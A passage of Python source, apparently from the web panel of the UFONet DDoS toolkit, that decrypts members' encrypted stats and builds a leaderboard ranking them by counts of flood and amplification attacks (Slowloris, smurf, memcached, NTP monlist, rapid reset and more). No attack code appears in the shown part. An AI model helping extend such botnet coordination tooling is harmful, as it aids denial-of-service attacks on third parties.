                self.pages["/cmd_decrypt_moderator_board_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_decrypt_grid":
            self.pages["/cmd_decrypt_grid"] = "<pre>Waiting for decrypting results...</pre>"
            try:
                grid_key = pGet["grid_key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                grid_key = ""
            end_mark = "[Info] [AI] End of decryption."
            if grid_key != "": # grid decryption
                # Mothership stats counters
                mothership_members = 0
                unknown_members = 0
                member_1 = 0 # Rookie
                member_2 = 0 # Mercenary
                member_3 = 0 # Bandit
                member_4 = 0 # UFOmmander!
                member_5 = 0 # UFOl33t!
                mothership_missions = 0
                mothership_transferred = 0
                mothership_attacks = 0
                mothership_loic = 0
                mothership_loris = 0
                mothership_ufosyn = 0
                mothership_spray = 0
                mothership_smurf = 0
                mothership_xmas = 0
                mothership_nuke = 0
                mothership_tachyon = 0
                mothership_monlist = 0
                mothership_fraggle = 0
                mothership_sniper = 0
                mothership_ufoack = 0
                mothership_uforst = 0
                mothership_droper = 0
                mothership_overlap = 0
                mothership_pinger = 0
                mothership_ufoudp = 0
                mothership_memcached = 0
                mothership_chargen = 0
                mothership_cldap = 0
                mothership_ssdp = 0
                mothership_qotd = 0
                mothership_tftp = 0
                mothership_wsdisco = 0
                mothership_coap = 0
                mothership_mssql = 0
                mothership_arms = 0
                mothership_plex = 0
                mothership_netbios = 0
                mothership_ripv1 = 0
                mothership_middlebox = 0
                mothership_slowread = 0
                mothership_goldeneye = 0
                mothership_rapidreset = 0
                mothership_finflood = 0
                mothership_chargo = 0
                mothership_dorking = 0
                mothership_maxchargo = 0
                nodec_text = "KEY?"
                grid_table = "<center><u>MEMBERS STATS:</u></center><br><table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><a id='filter_nickname' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('nickname','"+str(grid_key)+"')>NICK:</a></td><td align='center'><a id='filter_ranking' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('ranking','"+str(grid_key)+"')>RANK:</a></td><td align='center'><a id='filter_chargo' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('chargo','"+str(grid_key)+"')>CHARGO:</a></td><td align='center'><a id='filter_dorking' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('dorking','"+str(grid_key)+"')>DORKING:</a></td><td align='center'><a id='filter_transf' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('transferred','"+str(grid_key)+"')>TRANSF:</a></td><td align='center'><a id='filter_maxchargo' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('maxchargo','"+str(grid_key)+"')>MAX.CHARGO:</a></td><td align='center'><a id='filter_missions' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('missions','"+str(grid_key)+"')>MISSIONS:</a></td><td align='center'><a id='filter_attacks' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('attacks','"+str(grid_key)+"')>ATTACKS:</a></td><td align='center'><a id='filter_loic' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('loic','"+str(grid_key)+"')>LOIC:</a></td><td align='center'><a id='filter_loris' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('loris','"+str(grid_key)+"')>LORIS:</a></td><td align='center'><a id='filter_ufosyn' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('ufosyn','"+str(grid_key)+"')>UFOSYN:</a></td><td align='center'><a id='filter_spray' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('spray','"+str(grid_key)+"')>SPRAY:</a></td><td align='center'><a id='filter_smurf' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('smurf','"+str(grid_key)+"')>SMURF:</a></td><td align='center'><a id='filter_xmas' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('xmas','"+str(grid_key)+"')>XMAS:</a></td><td align='center'><a id='filter_nuke' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('nuke','"+str(grid_key)+"')>NUKE:</a></td><td align='center'><a id='filter_tachyon' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('tachyon','"+str(grid_key)+"')>TACHYON:</a></td><td align='center'><a id='filter_monlist' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('monlist','"+str(grid_key)+"')>MONLIST:</a></td><td align='center'><a id='filter_fraggle' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('fraggle','"+str(grid_key)+"')>FRAGGLE:</a></td><td align='center'><a id='filter_sniper' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('sniper','"+str(grid_key)+"')>SNIPER:</a></td><td align='center'><a id='filter_ufoack' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('ufoack','"+str(grid_key)+"')>UFOACK:</a></td><td align='center'><a id='filter_uforst' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('uforst','"+str(grid_key)+"')>UFORST:</a></td><td align='center'><a id='filter_droper' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('droper','"+str(grid_key)+"')>DROPER:</a></td><td align='center'><a id='filter_overlap' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('overlap','"+str(grid_key)+"')>OVERLAP:</a></td><td align='center'><a id='filter_pinger' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('pinger','"+str(grid_key)+"')>PINGER:</a></td><td align='center'><a id='filter_ufoudp' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('ufoudp','"+str(grid_key)+"')>UFOUDP:</a></td><td align='center'><a id='filter_memcached' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('memcached','"+str(grid_key)+"')>MEMCACHED:</a></td><td align='center'><a id='filter_chargen' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('chargen','"+str(grid_key)+"')>CHARGEN:</a></td><td align='center'><a id='filter_cldap' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('cldap','"+str(grid_key)+"')>CLDAP:</a></td><td align='center'><a id='filter_ssdp' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('ssdp','"+str(grid_key)+"')>SSDP:</a></td><td align='center'><a id='filter_qotd' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('qotd','"+str(grid_key)+"')>QOTD:</a></td><td align='center'><a id='filter_tftp' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('tftp','"+str(grid_key)+"')>TFTP:</a></td><td align='center'><a id='filter_wsdisco' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('wsdisco','"+str(grid_key)+"')>WSDISCO:</a></td><td align='center'><a id='filter_coap' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('coap','"+str(grid_key)+"')>COAP:</a></td><td align='center'><a id='filter_mssql' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('mssql','"+str(grid_key)+"')>MSSQL:</a></td><td align='center'><a id='filter_arms' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('arms','"+str(grid_key)+"')>ARMS:</a></td><td align='center'><a id='filter_plex' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('plex','"+str(grid_key)+"')>PLEX:</a></td><td align='center'><a id='filter_netbios' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('netbios','"+str(grid_key)+"')>NETBIOS:</a></td><td align='center'><a id='filter_ripv1' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('ripv1','"+str(grid_key)+"')>RIPV1:</a></td><td align='center'><a id='filter_middlebox' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('middlebox','"+str(grid_key)+"')>MIDDLEBOX:</a></td><td align='center'><a id='filter_slowread' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('slowread','"+str(grid_key)+"')>SLOWREAD:</a></td><td align='center'><a id='filter_goldeneye' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('goldeneye','"+str(grid_key)+"')>GOLDENEYE:</a></td><td align='center'><a id='filter_rapidreset' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('rapidreset','"+str(grid_key)+"')>RAPIDRESET:</a></td><td align='center'><a id='filter_finflood' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('finflood','"+str(grid_key)+"')>FINFLOOD:</a></td><td align='center'><a id='filter_contact' style='color:red;text-decoration:underline red;' onclick=javascript:GridFilter('contact','"+str(grid_key)+"')>CONTACT:</a></td></tr>"
                grid_key = pGet["grid_key"]
                f = open("/tmp/out", "w")
                self.list_grid_rev = reversed(self.list_grid) # order by DESC
                for m in self.list_grid_rev: # rev(msg) = nickname, ranking, chargo, dorking, transf, maxchargo, missions, attacks, loic, loris, ufosyn, spray, smurf, xmas, nuke, tachyon, monlist, fraggle, sniper, ufoack, uforst, droper, overlap, pinger, ufoudp, [v2: memcached..finflood], contact, ID
                    if grid_msg_sep in m:
                        version = m.count(grid_msg_sep) # check UFONet stream version (10->0.9|11->1.0|12->1.1|13->1.2|14->1.2.1|15->1.3|16->1.4|26->1.5-1.9|44->2.0)
                        m = m.split(grid_msg_sep)
                        mothership_members = mothership_members + 1 # add new registered member to mothership stats
                        grid_memcached = grid_chargen = grid_cldap = grid_ssdp = grid_qotd = grid_tftp = grid_wsdisco = grid_coap = grid_mssql = grid_arms = grid_plex = grid_netbios = grid_ripv1 = grid_middlebox = grid_slowread = grid_goldeneye = grid_rapidreset = grid_finflood = nodec_text
                        grid_nickname = m[0] # nickname
                        self.decrypt(grid_key, grid_nickname)
                        if self.decryptedtext:
                            grid_nickname = self.decryptedtext
                        else:
                            grid_nickname = nodec_text
                            unknown_members = unknown_members + 1 # add members as unknown
                        self.decryptedtext = "" # clean decryptedtext buffer
                        if len(grid_nickname) > 12 or len(grid_nickname) < 3: # m[0] = grid_nickname (>str3<str12)
                            grid_nickname = "Anonymous"
                        else: 
                            grid_nickname = str(grid_nickname) # nickname
                        grid_ranking = m[1] # ranking
                        self.decrypt(grid_key, grid_ranking)
                        if self.decryptedtext:
                            try:
                                grid_ranking = int(self.decryptedtext)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_ranking = nodec_text
                        else:
                            grid_ranking = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        if grid_ranking == 1: #Rookie
                            grid_ranking = "<font color='white' size='4'>*</font>"
                            member_1 = member_1 + 1
                        elif grid_ranking == 2: # Mercenary
                            grid_ranking = "<font color='cyan' size='4'>**</font>"
                            member_2 = member_2 + 1
                        elif grid_ranking == 3: # Bandit 
                            grid_ranking = "<font color='blueviolet' size='4'>***</font>"
                            member_3 = member_3 + 1
                        elif grid_ranking == 4: # UFOmmander!
                            grid_ranking = "<font color='blue' size='4'>****</font>"
                            member_4 = member_4 + 1
                        elif grid_ranking == 5: # UFOl33t!
                            grid_ranking = "<font color='red' size='4'>&#x25BC;</font>"
                            member_5 = member_5 + 1
                        else:
                            grid_ranking = nodec_text
                        grid_totalchargo = m[2] # total chargo
                        self.decrypt(grid_key, grid_totalchargo)
                        if self.decryptedtext:
                            grid_totalchargo = self.decryptedtext
                        else:
                            grid_totalchargo = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        try: # parse for int
                            grid_totalchargo = int(grid_totalchargo)
                            mothership_chargo = mothership_chargo + grid_totalchargo
                        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                            grid_totalchargo = nodec_text
                        grid_dorking = m[3] # dorking
                        self.decrypt(grid_key, grid_dorking)
                        if self.decryptedtext:
                            grid_dorking = self.decryptedtext
                        else:
                            grid_dorking = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        try: # parse for int
                            grid_dorking = int(grid_dorking)
                            mothership_dorking = mothership_dorking + grid_dorking
                        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                            grid_dorking = nodec_text
                        grid_transferred = m[4] # transferred
                        self.decrypt(grid_key, grid_transferred)
                        if self.decryptedtext:
                            grid_transferred = self.decryptedtext
                        else:
                            grid_transferred = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        try: # parse for int
                            grid_transferred = int(grid_transferred)
                            mothership_transferred = mothership_transferred + grid_transferred
                        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                            grid_transferred = nodec_text
                        grid_maxchargo = m[5] # maxchargo
                        self.decrypt(grid_key, grid_maxchargo)
                        if self.decryptedtext:
                            grid_maxchargo = self.decryptedtext
                        else:
                            grid_maxchargo = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        try: # parse for int
                            grid_maxchargo = int(grid_maxchargo)
                            mothership_maxchargo = mothership_maxchargo + grid_maxchargo
                        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                            grid_maxchargo = nodec_text
                        grid_missions = m[6] # missions
                        self.decrypt(grid_key, grid_missions)
                        if self.decryptedtext:
                            grid_missions = self.decryptedtext
                        else:
                            grid_missions = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        try: # parse for int
                            grid_missions = int(grid_missions)
                            mothership_missions = mothership_missions + grid_missions
                        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                            grid_missions = nodec_text
                        grid_attacks = m[7] # attacks
                        self.decrypt(grid_key, grid_attacks)
                        if self.decryptedtext:
                            grid_attacks = self.decryptedtext
                        else:
                            grid_attacks = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        try: # parse for int
                            grid_attacks = int(grid_attacks)
                            mothership_attacks = mothership_attacks + grid_attacks
                        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                            grid_attacks = nodec_text
                        grid_loic = m[8] # loic
                        self.decrypt(grid_key, grid_loic)
                        if self.decryptedtext:
                            grid_loic = self.decryptedtext
                        else:
                            grid_loic = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        try: # parse for int
                            grid_loic = int(grid_loic)
                            mothership_loic = mothership_loic + grid_loic
                        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                            grid_loic = nodec_text
                        if version > 17 or version == 17 or version == 16 or version == 15 or version == 12 or version == 11: 
                            grid_loris = m[9] # loris
                            self.decrypt(grid_key, grid_loris)
                            if self.decryptedtext:
                                grid_loris = self.decryptedtext
                            else:
                                grid_loris = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_loris = int(grid_loris)
                                mothership_loris = mothership_loris + grid_loris
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_loris = nodec_text
                        else: 
                            grid_loris = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not loris present
                            self.decrypt(grid_key, grid_loris)
                            if self.decryptedtext:
                                grid_loris = self.decryptedtext
                            else:
                                grid_loris = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_loris = int(grid_loris)
                                mothership_loris = mothership_loris + grid_loris
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_loris = nodec_text
                        if version > 17 or version == 17 or version == 16 or version == 15 or version == 12: 
                            grid_ufosyn = m[10] # ufosyn
                            self.decrypt(grid_key, grid_ufosyn)
                            if self.decryptedtext:
                                grid_ufosyn = self.decryptedtext
                            else:
                                grid_ufosyn = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_ufosyn = int(grid_ufosyn)
                                mothership_ufosyn = mothership_ufosyn + grid_ufosyn
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_ufosyn = nodec_text
                        else:
                            grid_ufosyn = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not ufosyn present
                            self.decrypt(grid_key, grid_ufosyn)
                            if self.decryptedtext:
                                grid_ufosyn = self.decryptedtext
                            else:
                                grid_ufosyn = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_ufosyn = int(grid_ufosyn)
                                mothership_ufosyn = mothership_ufosyn + grid_ufosyn
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_ufosyn = nodec_text
                        if version > 17 or version == 17 or version == 16 or version == 15: 
                            grid_spray = m[11] # spray
                            self.decrypt(grid_key, grid_spray)
                            if self.decryptedtext:
                                grid_spray = self.decryptedtext
                            else:
                                grid_spray = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_spray = int(grid_spray)
                                mothership_spray = mothership_spray + grid_spray
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_spray = nodec_text
                        else:
                            grid_spray = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not spray present
                            self.decrypt(grid_key, grid_spray)
                            if self.decryptedtext:
                                grid_spray = self.decryptedtext
                            else:
                                grid_spray = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_spray = int(grid_spray)
                                mothership_spray = mothership_spray + grid_spray
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_spray = nodec_text
                        if version > 17 or version == 17 or version == 16 or version == 15: 
                            grid_smurf = m[12] # smurf
                            self.decrypt(grid_key, grid_smurf)
                            if self.decryptedtext:
                                grid_smurf = self.decryptedtext
                            else:
                                grid_smurf = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_smurf = int(grid_smurf)
                                mothership_smurf = mothership_smurf + grid_smurf
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_smurf = nodec_text
                        else:
                            grid_smurf = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not smurf present
                            self.decrypt(grid_key, grid_smurf)
                            if self.decryptedtext:
                                grid_smurf = self.decryptedtext
                            else:
                                grid_smurf = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_smurf = int(grid_smurf)
                                mothership_smurf = mothership_smurf + grid_smurf
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_smurf = nodec_text
                        if version > 17 or version == 17 or version == 16 or version == 15: 
                            grid_xmas = m[13] # xmas
                            self.decrypt(grid_key, grid_xmas)
                            if self.decryptedtext:
                                grid_xmas = self.decryptedtext
                            else:
                                grid_xmas = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_xmas = int(grid_xmas)
                                mothership_xmas = mothership_xmas + grid_xmas
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_xmas = nodec_text
                        else:
                            grid_xmas = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not xmas present
                            self.decrypt(grid_key, grid_xmas)
                            if self.decryptedtext:
                                grid_xmas = self.decryptedtext
                            else:
                                grid_xmas = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_xmas = int(grid_xmas)
                                mothership_xmas = mothership_xmas + grid_xmas
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_xmas = nodec_text
                        if version > 17 or version == 17 or version == 16: 
                            grid_nuke = m[14] # nuke
                            self.decrypt(grid_key, grid_nuke)
                            if self.decryptedtext:
                                grid_nuke = self.decryptedtext
                            else:
                                grid_nuke = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_nuke = int(grid_nuke)
                                mothership_nuke = mothership_nuke + grid_nuke
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_nuke = nodec_text
                        else:
                            grid_nuke = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not nuke present
                            self.decrypt(grid_key, grid_nuke)
                            if self.decryptedtext:
                                grid_nuke = self.decryptedtext
                            else:
                                grid_nuke = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_nuke = int(grid_nuke)
                                mothership_nuke = mothership_nuke + grid_nuke
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_nuke = nodec_text
                        if version > 17 or version == 17: 
                            grid_tachyon = m[15] # tachyon
                            self.decrypt(grid_key, grid_tachyon)
                            if self.decryptedtext:
                                grid_tachyon = self.decryptedtext
                            else:
                                grid_tachyon = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_tachyon = int(grid_tachyon)
                                mothership_tachyon = mothership_tachyon + grid_tachyon
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_tachyon = nodec_text
                        else:
                            grid_tachyon = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not tachyon present
                            self.decrypt(grid_key, grid_tachyon)
                            if self.decryptedtext:
                                grid_tachyon = self.decryptedtext
                            else:
                                grid_tachyon = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_tachyon = int(grid_tachyon)
                                mothership_tachyon = mothership_tachyon + grid_tachyon
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_tachyon = nodec_text
                        if version > 17: 
                            grid_monlist = m[16] # monlist
                            self.decrypt(grid_key, grid_monlist)
                            if self.decryptedtext:
                                grid_monlist = self.decryptedtext
                            else:
                                grid_monlist = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_monlist = int(grid_monlist)
                                mothership_monlist = mothership_monlist + grid_monlist
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_monlist = nodec_text
                            grid_fraggle = m[17] # fraggle
                            self.decrypt(grid_key, grid_fraggle)
                            if self.decryptedtext:
                                grid_fraggle = self.decryptedtext
                            else:
                                grid_fraggle = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_fraggle = int(grid_fraggle)
                                mothership_fraggle = mothership_fraggle + grid_fraggle
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_fraggle = nodec_text
                            grid_sniper = m[18] # sniper
                            self.decrypt(grid_key, grid_sniper)
                            if self.decryptedtext:
                                grid_sniper = self.decryptedtext
                            else:
                                grid_sniper = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_sniper = int(grid_sniper)
                                mothership_sniper = mothership_sniper + grid_sniper
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_sniper = nodec_text
                            grid_ufoack = m[19] # ufoack
                            self.decrypt(grid_key, grid_ufoack)
                            if self.decryptedtext:
                                grid_ufoack = self.decryptedtext
                            else:
                                grid_ufoack = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_ufoack = int(grid_ufoack)
                                mothership_ufoack = mothership_ufoack + grid_ufoack
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_ufoack = nodec_text
                            grid_uforst = m[20] # uforst
                            self.decrypt(grid_key, grid_uforst)
                            if self.decryptedtext:
                                grid_uforst = self.decryptedtext
                            else:
                                grid_uforst = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_uforst = int(grid_uforst)
                                mothership_uforst = mothership_uforst + grid_uforst
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_uforst = nodec_text
                            grid_droper = m[21] # droper
                            self.decrypt(grid_key, grid_droper)
                            if self.decryptedtext:
                                grid_droper = self.decryptedtext
                            else:
                                grid_droper = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_droper = int(grid_droper)
                                mothership_droper = mothership_droper + grid_droper
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_droper = nodec_text
                            grid_overlap = m[22] # overlap
                            self.decrypt(grid_key, grid_overlap)
                            if self.decryptedtext:
                                grid_overlap = self.decryptedtext
                            else:
                                grid_overlap = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_overlap = int(grid_overlap)
                                mothership_overlap = mothership_overlap + grid_overlap
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_overlap = nodec_text
                            grid_pinger = m[23] # pinger
                            self.decrypt(grid_key, grid_pinger)
                            if self.decryptedtext:
                                grid_pinger = self.decryptedtext
                            else:
                                grid_pinger = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_pinger = int(grid_pinger)
                                mothership_pinger = mothership_pinger + grid_pinger
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_pinger = nodec_text
                            grid_ufoudp = m[24] # ufoudp
                            self.decrypt(grid_key, grid_ufoudp)
                            if self.decryptedtext:
                                grid_ufoudp = self.decryptedtext
                            else:
                                grid_ufoudp = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_ufoudp = int(grid_ufoudp)
                                mothership_ufoudp = mothership_ufoudp + grid_ufoudp
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_ufoudp = nodec_text
                            if version > 26: # v2.0: 18 new mods at positions 25-42
                                _new_pos = [
                                    (25, 'memcached'), (26, 'chargen'), (27, 'cldap'), (28, 'ssdp'),
                                    (29, 'qotd'), (30, 'tftp'), (31, 'wsdisco'), (32, 'coap'),
                                    (33, 'mssql'), (34, 'arms'), (35, 'plex'), (36, 'netbios'),
                                    (37, 'ripv1'), (38, 'middlebox'), (39, 'slowread'),
                                    (40, 'goldeneye'), (41, 'rapidreset'), (42, 'finflood'),
                                ]
                                for _idx, _name in _new_pos:
                                    try:
                                        _enc = m[_idx]
                                    except Exception:
                                        _enc = ""
                                    self.decrypt(grid_key, _enc)
                                    _dec = self.decryptedtext if self.decryptedtext else nodec_text
                                    self.decryptedtext = ""
                                    try:
                                        _dec_int = int(_dec)
                                        if _name == 'memcached':   mothership_memcached = mothership_memcached + _dec_int; grid_memcached = _dec_int
                                        elif _name == 'chargen':   mothership_chargen = mothership_chargen + _dec_int; grid_chargen = _dec_int
                                        elif _name == 'cldap':     mothership_cldap = mothership_cldap + _dec_int; grid_cldap = _dec_int
                                        elif _name == 'ssdp':      mothership_ssdp = mothership_ssdp + _dec_int; grid_ssdp = _dec_int
                                        elif _name == 'qotd':      mothership_qotd = mothership_qotd + _dec_int; grid_qotd = _dec_int
                                        elif _name == 'tftp':      mothership_tftp = mothership_tftp + _dec_int; grid_tftp = _dec_int
                                        elif _name == 'wsdisco':   mothership_wsdisco = mothership_wsdisco + _dec_int; grid_wsdisco = _dec_int
                                        elif _name == 'coap':      mothership_coap = mothership_coap + _dec_int; grid_coap = _dec_int
                                        elif _name == 'mssql':     mothership_mssql = mothership_mssql + _dec_int; grid_mssql = _dec_int
                                        elif _name == 'arms':      mothership_arms = mothership_arms + _dec_int; grid_arms = _dec_int
                                        elif _name == 'plex':      mothership_plex = mothership_plex + _dec_int; grid_plex = _dec_int
                                        elif _name == 'netbios':   mothership_netbios = mothership_netbios + _dec_int; grid_netbios = _dec_int
                                        elif _name == 'ripv1':     mothership_ripv1 = mothership_ripv1 + _dec_int; grid_ripv1 = _dec_int
                                        elif _name == 'middlebox': mothership_middlebox = mothership_middlebox + _dec_int; grid_middlebox = _dec_int
                                        elif _name == 'slowread':  mothership_slowread = mothership_slowread + _dec_int; grid_slowread = _dec_int
                                        elif _name == 'goldeneye': mothership_goldeneye = mothership_goldeneye + _dec_int; grid_goldeneye = _dec_int
                                        elif _name == 'rapidreset':mothership_rapidreset = mothership_rapidreset + _dec_int; grid_rapidreset = _dec_int
                                        elif _name == 'finflood':  mothership_finflood = mothership_finflood + _dec_int; grid_finflood = _dec_int
                                    except Exception:
                                        if _name == 'memcached':   grid_memcached = nodec_text
                                        elif _name == 'chargen':   grid_chargen = nodec_text
                                        elif _name == 'cldap':     grid_cldap = nodec_text
                                        elif _name == 'ssdp':      grid_ssdp = nodec_text
                                        elif _name == 'qotd':      grid_qotd = nodec_text
                                        elif _name == 'tftp':      grid_tftp = nodec_text
                                        elif _name == 'wsdisco':   grid_wsdisco = nodec_text
                                        elif _name == 'coap':      grid_coap = nodec_text
                                        elif _name == 'mssql':     grid_mssql = nodec_text
                                        elif _name == 'arms':      grid_arms = nodec_text
                                        elif _name == 'plex':      grid_plex = nodec_text
                                        elif _name == 'netbios':   grid_netbios = nodec_text
                                        elif _name == 'ripv1':     grid_ripv1 = nodec_text
                                        elif _name == 'middlebox': grid_middlebox = nodec_text
                                        elif _name == 'slowread':  grid_slowread = nodec_text
                                        elif _name == 'goldeneye': grid_goldeneye = nodec_text
                                        elif _name == 'rapidreset':grid_rapidreset = nodec_text
                                        elif _name == 'finflood':  grid_finflood = nodec_text
                        else:
                            grid_monlist = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not monlist present
                            self.decrypt(grid_key, grid_monlist)
                            if self.decryptedtext:
                                grid_monlist = self.decryptedtext
                            else:
                                grid_monlist = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_monlist = int(grid_monlist)
                                mothership_monlist = mothership_monlist + grid_monlist
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_monlist = nodec_text
                            grid_fraggle = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not fraggle present
                            self.decrypt(grid_key, grid_fraggle)
                            if self.decryptedtext:
                                grid_fraggle = self.decryptedtext
                            else:
                                grid_fraggle = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_fraggle = int(grid_fraggle)
